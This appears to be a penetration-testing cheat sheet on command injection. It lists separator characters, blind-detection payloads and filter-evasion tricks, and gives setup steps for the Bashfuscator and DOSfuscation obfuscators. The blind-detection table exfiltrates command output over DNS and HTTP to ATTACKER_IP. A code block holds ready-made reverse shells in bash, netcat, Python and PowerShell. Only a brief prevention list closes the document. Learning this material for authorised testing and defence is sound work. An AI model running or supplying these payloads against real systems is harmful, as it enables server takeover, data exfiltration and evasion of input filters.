### What is It:
Command injection is a server-side input validation flaw that allows attackers to insert and execute arbitrary system commands on the backend web server. This vulnerability is especially severe since it could lead to complete server and network compromises via remote code execution. Usually command injection vulnerabilities arise when user input is fed into a function, directly or indirectly, that executes system commands. 
### How to Find It
You can identify command injection vulnerabilities by inserting special characters at the end of inputs to test for errors. 
#### Commands:

| Command | Description                                                            |
| ------- | ---------------------------------------------------------------------- |
| `;`     | Semicolon (Command Separator)                                          |
| `\n`    | New Line (Splits commands across multiple lines)                       |
| `&`     | Ampersand (Do X and Do Y Immediately)                                  |
| \|      | Pipe (Send X output to Y command)                                      |
| `&&`    | Double ampersand (Do X, Wait for X to finish, and Do Y) (AND operator) |
| \|\|    | Double pipe (OR operator)                                              |
| ``      | Sub-shell (Executes command and outputs in standard output)            |
| `$()`   | Sub-shell (Command Substitution with variables)                        |
It is best to URL-encode every special character to ensure it can be properly processed by the backend rather than being ignored or rejected for being invalid characters.

### How to Exploit it:
Simply insert the command you want to run on the remote host and it will be executed. This is the most simplest vulnerability to exploit as you don't even need a web shell unless it's blind. 

#### Blind Command Injection Detection
When there's no command output reflected on the page, you can't see if injection worked. Confirm it out of band using a time delay, a network callback, or by writing output to a file you can reach. Chain the probe onto the input with a separator.

| Payload                                      | Description                                                          |
| -------------------------------------------- | ------------------------------------------------------------------- |
| `; ping -c 10 127.0.0.1`                     | Time-based, response hangs ~10s if injected (Windows: `ping -n 10`) |
| `; sleep 10`                                 | Time-based confirmation                                             |
| `; nslookup $(whoami).ATTACKER_IP`           | OOB DNS exfiltration, read the subdomain in your DNS/tcpdump logs    |
| `; curl http://ATTACKER_IP/$(whoami)`        | OOB HTTP callback carrying command output in the path               |
| `; whoami > /var/www/html/out.txt`           | Redirect output to a web-readable file, then browse to it           |

#### Reverse Shell Payloads
Once injection is confirmed, upgrade to a shell. Start `nc -lvnp PORT` first. If special characters are filtered or mangled, use the base64 variant. URL-encode the whole payload when injecting over HTTP.

```bash
# Bash
bash -c 'bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1'
# Base64-wrapped bash (survives most character filtering)
echo 'bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1' | base64    # then run:
bash -c '{echo,BASE64}|{base64,-d}|bash'
# Netcat (mkfifo, when -e is unavailable)
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc ATTACKER_IP PORT >/tmp/f
# Python
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("ATTACKER_IP",PORT));[os.dup2(s.fileno(),f) for f in(0,1,2)];subprocess.call(["/bin/sh","-i"])'
# PowerShell (Windows)
powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('ATTACKER_IP',PORT);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$sby=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sby,0,$sby.Length);$s.Flush()}"
```

#### Filter Evasion Commands:
To effectively evade filters first identify disallowed characters. You can then try filter evasions on the disallowed characters on a case by case basis. For advanced testing consider fuzzing with a wordlist of common special characters to see which ones return different results.  

| Command                                | Description                                                                                                                       |
| -------------------------------------- | --------------------------------------------------------------------------------------------------------------------------------- |
| URL-Encoding                           | Can bypass basic filters and helps with compatibility                                                                             |
| Tabs (%09)                             | Acts the same as spaces, Linux and Windows both support tabs to separate arguments                                                |
| ${IFS}                                 | Bash Internal Field Separator (Bash environment variable that resolves to a space)                                                |
| {BASE, FLAG}                           | Bash Brace Expressions (Commands can be executed between curly brackets with commas if spaces are blacklisted in all other forms) |
| ${PATH:0:1}                            | Bash Slash Environment Variable                                                                                                   |
| ${LS_COLORS:10:1}                      | Bash Semicolon Environment Variable                                                                                               |
| %HOMEPATH:~6,-11%                      | PowerShell Slash Environment Variable                                                                                             |
| `$env:PROGRAMFILES[10]`                | PowerShell Space Environment Variable                                                                                             |
| `$(tr '!-}' '"-~'<<<[)`                | Forward Slash via Character Shifting (Bash)                                                                                       |
| `'`,`"`                                | Bash Ignored Characters (Used to separate letters in commands) (Must be a even amount and same type)                              |
| `$@`,`\`                               | Bash Ignored Characters (Order and type don't matter)                                                                             |
| `^`                                    | PowerShell Ignored Character                                                                                                      |
| Case Manipulation                      | Mixing uppercase and lowercase characters (PowerShell is case insensitive)                                                        |
| `$(tr "[A-Z]" "[a-z]"<<<"COMMAND")`    | Bash Alternative to Case Manipulation                                                                                             |
| `$(rev<<<'COMMAND')`                   | Bash Command Reversing (Reverses the inputted string)                                                                             |
| `iex "$('COMMAND'[-1..-20] -join '')"` | PowerShell Command Reversing (Reverses the inputted string)                                                                       |
| Base64 Encoding                        | You can input a base64 string with a decoder command to bypass filters                                                            |

#### Linux (Bashfuscator)
```Bash
#1
git clone https://github.com/Bashfuscator/Bashfuscator
#2
cd Bashfuscator
#3
pip3 install setuptools==65
#4
python3 setup.py install --user
#5
cd ./bashfuscator/bin/
#6
./bashfuscator -c 'COMMAND'
```

#### Windows (DOSfuscation)
```PowerShell
#1
git clone https://github.com/danielbohannon/Invoke-DOSfuscation.git
#2
cd Invoke-DOSfuscation
#3
Import-Module .\Invoke-DOSfuscation.psd1
#4
Invoke-DOSfuscation
#5
SET COMMAND #insert command
#6
encoding
#7
#integar encoding type
1
```
### How to Prevent It:
You can prevent command injection vulnerabilities with the following controls:
1. Input Validation - checking user input against a strictly defined format ensures special characters and obfuscated inputs can't bypass basic blacklists or whitelists
2. Input Sanitization - filtering user input (often downstream of input validation) and removing special characters that aren't necessary for the expected input format
3. Server Configurations - ensure the backend server is hardened in the rare case a payload does slip through by configuring a Web Application Firewall (WAF), restricting the user running web services to least privilege access controls, preventing commonly abused functions (e.g. system()), limiting the accessibility of the server to a specific web root directory, rejecting double-encoded and non-ASCII inputs, and avoiding using outdated libraries or modules